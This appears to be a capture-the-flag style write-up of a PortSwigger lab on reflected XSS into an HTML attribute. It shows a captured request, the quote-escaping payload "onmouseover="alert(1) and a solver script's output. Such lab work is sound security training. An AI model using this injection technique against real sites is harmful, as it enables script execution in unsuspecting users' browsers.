# Lab: Reflected XSS into attribute with angle brackets HTML-encoded

### Instructions

This lab contains a reflected cross-site scripting vulnerability in the search blog functionality where angle brackets are HTML-encoded. To solve this lab, perform a cross-site scripting attack that injects an attribute and calls the `alert` function. 

Hint:

Just because you're able to trigger the `alert()` yourself doesn't mean that this will work on the victim. You may need to try injecting your proof-of-concept payload with a variety of different attributes before you find one that successfully executes in the victim's browser. 

### Solution

Using the search feature we can capture a request in Burp:

```
GET /?search=test HTTP/2
Host: 0a7900c4035860f080eaee4f008b0043.web-security-academy.net
Cookie: session=R5C5akFbr50WT8SN6Un76Yf4BuOO1z2T
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://0a7900c4035860f080eaee4f008b0043.web-security-academy.net/
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
Connection: keep-alive 
```

In the response we notice that the string is encloses in quotes:

```
0 search results for 'test'
```

Let's create a payload to escape the quotes and execute an `alert()`:

```
"onmouseover="alert(1)
```

Submitting this solves the lab.

### Python Solution

See `xss_07.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_07_reflected_xss_into_attribute_with_angle_brackets_html-encoded]
└─$ python xss_07.py https://0af700b303fb41998254388f00ab005c.web-security-academy.net/
[*] Performing XSS to trigger an alert
[+] Payload is: "onmouseover="alert(1)
[+] Lab solved!
```